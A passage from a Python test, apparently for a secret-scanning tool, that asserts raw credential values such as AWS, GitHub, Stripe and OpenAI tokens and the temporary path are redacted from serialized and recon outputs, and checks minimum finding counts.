        gl_tok,
        slack_tok,
        stripe_tok,
        openai_tok,
        google_key,
        jwt_tok,
        entropy_val,
    ):
        assert raw not in serialized

    recon = build_recon_model(tmp_path)
    assert recon["summary"]["iac_findings_count"] >= 10
    assert recon["summary"]["secret_findings_count"] >= 8
    recon_json = json.dumps(recon)
    assert str(tmp_path) not in recon_json
    for raw in (
        aws_key,
        gh_tok,
        gl_tok,
        slack_tok,
        stripe_tok,
        openai_tok,
        google_key,
        jwt_tok,
        entropy_val,
    ):
        assert raw not in recon_json
